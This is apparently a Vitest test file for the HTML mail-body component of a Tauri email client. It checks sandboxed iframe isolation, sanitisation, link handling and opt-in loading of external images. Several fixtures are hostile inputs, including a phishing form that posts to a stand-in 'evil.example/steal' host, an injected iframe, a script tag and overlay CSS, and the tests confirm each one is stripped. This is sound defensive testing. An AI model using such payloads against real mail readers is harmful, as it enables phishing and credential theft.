import { render, screen, waitFor, fireEvent } from "@testing-library/react";
import { describe, it, expect, vi, beforeEach } from "vitest";
import { invoke } from "@tauri-apps/api/core";
import { openUrl } from "@tauri-apps/plugin-opener";
import { MailBody } from "../components/mail-view/MailBody";
import type { Mail } from "../types/mail";

vi.mock("@tauri-apps/api/core", () => ({
  invoke: vi.fn(),
}));

vi.mock("@tauri-apps/plugin-dialog", () => ({
  save: vi.fn(),
}));

vi.mock("@tauri-apps/plugin-opener", () => ({
  openUrl: vi.fn(() => Promise.resolve()),
}));

const mockInvoke = vi.mocked(invoke);
const mockOpenUrl = vi.mocked(openUrl);

function makeMail(overrides: Partial<Mail> = {}): Mail {
  return {
    id: "m1", account_id: "acc1", folder: "INBOX",
    message_id: "<msg1@example.com>", in_reply_to: null, references: null,
    from_addr: "alice@example.com", to_addr: "bob@example.com",
    cc_addr: null, subject: "件名",
    body_text: "本文テキスト", body_html: null,
    date: "2026-07-12T10:00:00+09:00", has_attachments: false,
    raw_size: null, uid: 1, flags: null, is_read: false, is_flagged: false,
    fetched_at: "2026-07-12T00:00:00",
    ...overrides,
  };
}

/** HTML本文を描画して隔離用iframeを取り出す */
function renderFrame(html: string): HTMLIFrameElement {
  const { container } = render(<MailBody mail={makeMail({ body_html: html })} />);
  const frame = container.querySelector("iframe");
  expect(frame).toBeTruthy();
  return frame as HTMLIFrameElement;
}

describe("MailBody", () => {
  beforeEach(() => {
    mockInvoke.mockReset();
  });

  it("renders body text", () => {
    render(<MailBody mail={makeMail()} />);
    expect(screen.getByText("本文テキスト")).toBeInTheDocument();
  });

  it("テキスト本文のみのメールではiframeを使わない", () => {
    const { container } = render(<MailBody mail={makeMail()} />);
    expect(container.querySelector("iframe")).toBeNull();
  });

  it("has_attachments のとき添付セクションを表示する", () => {
    render(<MailBody mail={makeMail({ has_attachments: true })} />);
    expect(
      screen.getByRole("button", { name: /添付ファイルを表示/ }),
    ).toBeInTheDocument();
  });

  it("本文未取得の行ではその旨と添付の取得方法を表示する", () => {
    render(
      <MailBody
        mail={makeMail({ body_text: null, has_attachments: true, body_omitted: true })}
      />,
    );
    expect(screen.getByText(/本文を取得していません/)).toBeInTheDocument();
    expect(screen.getByText(/添付は下の一覧から取得できます/)).toBeInTheDocument();
  });

  it("サイズだけ大きく本文を取得済みの行には本文未取得の表示を出さない", () => {
    // RFC822.SIZE 不明で全文を取った行や送信行は raw_size が上限を超えても本文がある
    render(<MailBody mail={makeMail({ raw_size: 30 * 1024 * 1024 })} />);
    expect(screen.queryByText(/本文を取得していません/)).not.toBeInTheDocument();
  });

  it("アーカイブ済みの本文未取得の行では添付を取得できるとは案内しない", () => {
    // アーカイブ済みはサーバー上の位置が分からず元メールを取得できない
    render(
      <MailBody
        mail={makeMail({
          folder: "Archive",
          body_text: null,
          has_attachments: true,
          body_omitted: true,
        })}
      />,
    );
    expect(screen.getByText(/本文を取得していません/)).toBeInTheDocument();
    expect(screen.queryByText(/添付は下の一覧から取得できます/)).not.toBeInTheDocument();
  });

  it("添付がないメールでは添付セクションを表示しない", () => {
    render(<MailBody mail={makeMail({ has_attachments: false })} />);
    expect(
      screen.queryByRole("button", { name: /添付ファイルを表示/ }),
    ).not.toBeInTheDocument();
  });

  // --- sandbox iframe 隔離（DOMPurifyバイパス時にTauri IPCへ到達させない第3層） ---

  describe("sandbox iframe 隔離", () => {
    it("HTML本文はsrcdoc付きsandbox iframeで描画する", () => {
      const frame = renderFrame("<p>こんにちは</p>");
      expect(frame.getAttribute("srcdoc")).toContain("<p>こんにちは</p>");
    });

    it("sandboxはallow-same-originのみ（allow-scriptsを付けない）", () => {
      const frame = renderFrame("<p>x</p>");
      expect(frame.getAttribute("sandbox")).toBe("allow-same-origin");
    });

    it("本文はアプリ本体のDOMツリーに直接展開されない", () => {
      const { container } = render(
        <MailBody mail={makeMail({ body_html: "<p id='direct'>本文</p>" })} />,
      );
      // iframe の srcdoc 属性としてのみ存在し、親文書の要素にはならない
      expect(container.querySelector("#direct")).toBeNull();
    });
  });

  it("cid参照を含む本文はget_inline_imagesの結果でdata URIに置換される", async () => {
    mockInvoke.mockResolvedValueOnce([
      { content_id: "logo123@example.com", data_uri: "data:image/png;base64,AAAA" },
    ]);
    const { container } = render(
      <MailBody
        mail={makeMail({
          has_attachments: true,
          body_html: '<img src="cid:logo123@example.com" alt="logo">',
        })}
      />,
    );

    await waitFor(() => {
      expect(container.querySelector("iframe")?.getAttribute("srcdoc")).toContain(
        "data:image/png;base64,AAAA",
      );
    });
    expect(mockInvoke).toHaveBeenCalledWith("get_inline_images", { mailId: "m1" });
  });

  it("cid参照がない本文ではget_inline_imagesを呼ばない", () => {
    render(
      <MailBody
        mail={makeMail({ has_attachments: true, body_html: "<p>本文</p>" })}
      />,
    );
    expect(mockInvoke).not.toHaveBeenCalledWith("get_inline_images", expect.anything());
  });

  // --- サニタイズの厳格化（フィッシングUI・UIリドレッシング対策） ---
  // iframe隔離後もサニタイズは第1層として維持される（MailBodyが適用していることの配線確認）

  describe("HTMLサニタイズ", () => {
    it("script要素を除去する", () => {
      const srcdoc = renderFrame('<p>hi</p><script>window.x=1</script>').getAttribute("srcdoc");
      expect(srcdoc).not.toContain("window.x=1");
    });

    it("form/input/button/textarea/selectを除去する（フィッシングUI対策）", () => {
      const srcdoc = renderFrame(
        '<form action="https://evil.example/steal"><input name="pw"><button>送信</button><textarea></textarea><select></select></form>',
      ).getAttribute("srcdoc") ?? "";
      for (const tag of ["<form", "<input", "<button", "<textarea", "<select"]) {
        expect(srcdoc, tag).not.toContain(tag);
      }
    });

    it("メール由来のstyle要素とstyle属性を除去する（UIリドレッシング対策）", () => {
      const srcdoc = renderFrame(
        '<style>body{display:none}</style><div style="position:fixed;inset:0">overlay</div>',
      ).getAttribute("srcdoc") ?? "";
      expect(srcdoc).not.toContain("display:none");
      expect(srcdoc).not.toContain("position:fixed");
      // テキスト自体は残る（除去するのは属性のみ）
      expect(srcdoc).toContain("overlay");
    });

    it("iframe/object/embedを除去する", () => {
      const srcdoc = renderFrame(
        '<iframe src="https://evil.example"></iframe><object data="x"></object><embed src="x">',
      ).getAttribute("srcdoc") ?? "";
      expect(srcdoc).not.toContain("evil.example");
      expect(srcdoc).not.toContain("<object");
      expect(srcdoc).not.toContain("<embed");
    });

    it("リンクに rel=noopener noreferrer を付与し target を除去する", () => {
      const srcdoc = renderFrame(
        '<a href="https://example.com" target="_blank">link</a>',
      ).getAttribute("srcdoc") ?? "";
      expect(srcdoc).toContain('rel="noopener noreferrer"');
      expect(srcdoc).not.toContain("_blank");
    });
  });

  // --- リンククリック制御(Webview遷移の禁止・外部ブラウザ強制) ---
  // jsdomはsrcdocをロードしないため、iframeのcontentDocumentにアンカーを注入して
  // MailBodyが張ったクリックリスナーの挙動を検証する

  describe("リンククリック", () => {
    function clickLinkInFrame(href: string) {
      const frame = renderFrame("<p>本文</p>");
      const doc = frame.contentDocument;
      expect(doc).toBeTruthy();
      const anchor = doc!.createElement("a");
      anchor.setAttribute("href", href);
      anchor.textContent = "link";
      doc!.body.appendChild(anchor);
      fireEvent.click(anchor);
    }

    beforeEach(() => {
      mockOpenUrl.mockClear();
    });

    it("httpsリンクは外部ブラウザで開きWebviewは遷移しない", () => {
      clickLinkInFrame("https://example.com/page");
      expect(mockOpenUrl).toHaveBeenCalledWith("https://example.com/page");
    });

    it("mailtoリンクは既定メールクライアントに渡す", () => {
      clickLinkInFrame("mailto:someone@example.com");
      expect(mockOpenUrl).toHaveBeenCalledWith("mailto:someone@example.com");
    });

    it("カスタムスキームのリンクは開かない（deep-link悪用対策）", () => {
      clickLinkInFrame("com.haiso666.pigeon://oauth/callback?x=1");
      expect(mockOpenUrl).not.toHaveBeenCalled();
    });

    it("相対URLのリンクは開かない", () => {
      clickLinkInFrame("/local/path");
      expect(mockOpenUrl).not.toHaveBeenCalled();
    });
  });

  // --- 外部画像の表示オプトイン（C9） ---
  // 既定では外部画像は遮断（サニタイズ+CSP）。ユーザーの明示操作でのみ
  // Rust経由で取得し data URI 化して表示する

  describe("外部画像オプトイン", () => {
    const htmlWithRemote = '<p>本文</p><img src="https://ex.com/a.png">';

    it("外部画像を含む本文では「画像を表示」ボタンを出す", () => {
      render(<MailBody mail={makeMail({ body_html: htmlWithRemote })} />);
      expect(
        screen.getByRole("button", { name: /画像を表示/ }),
      ).toBeInTheDocument();
    });

    it("外部画像がない本文ではボタンを出さない", () => {
      render(<MailBody mail={makeMail({ body_html: "<p>本文だけ</p>" })} />);
      expect(
        screen.queryByRole("button", { name: /画像を表示/ }),
      ).not.toBeInTheDocument();
    });

    it("テキスト本文のみのメールではボタンを出さない", () => {
      render(<MailBody mail={makeMail()} />);
      expect(
        screen.queryByRole("button", { name: /画像を表示/ }),
      ).not.toBeInTheDocument();
    });

    it("クリックでfetch_external_imagesを呼び、取得画像をdata URIで表示する", async () => {
      mockInvoke.mockResolvedValueOnce([
        { url: "https://ex.com/a.png", data_uri: "data:image/png;base64,BBBB" },
      ]);
      const { container } = render(
        <MailBody mail={makeMail({ body_html: htmlWithRemote })} />,
      );
      fireEvent.click(screen.getByRole("button", { name: /画像を表示/ }));

      await waitFor(() => {
        expect(
          container.querySelector("iframe")?.getAttribute("srcdoc"),
        ).toContain("data:image/png;base64,BBBB");
      });
      expect(mockInvoke).toHaveBeenCalledWith("fetch_external_images", {
        urls: ["https://ex.com/a.png"],
      });
      // 表示後はボタンが消える
      expect(
        screen.queryByRole("button", { name: /画像を表示/ }),
      ).not.toBeInTheDocument();
    });

    it("取得失敗時もクラッシュせずボタンが残る（再試行可能）", async () => {
      mockInvoke.mockRejectedValueOnce(new Error("network error"));
      render(<MailBody mail={makeMail({ body_html: htmlWithRemote })} />);
      const button = screen.getByRole("button", { name: /画像を表示/ });
      fireEvent.click(button);

      await waitFor(() => {
        expect(
          screen.getByRole("button", { name: /画像を表示/ }),
        ).toBeEnabled();
      });
    });
  });

  it("get_inline_imagesが失敗しても本文表示は壊れない", async () => {
    mockInvoke.mockRejectedValueOnce(new Error("network error"));
    const { container } = render(
      <MailBody
        mail={makeMail({
          has_attachments: true,
          body_html: '<img src="cid:missing@example.com">',
        })}
      />,
    );
    await waitFor(() => {
      expect(mockInvoke).toHaveBeenCalledWith("get_inline_images", { mailId: "m1" });
    });
    // cid未解決のままでもクラッシュしない
    expect(
      container.querySelector("iframe")?.getAttribute("srcdoc"),
    ).toContain("cid:missing@example.com");
  });
});
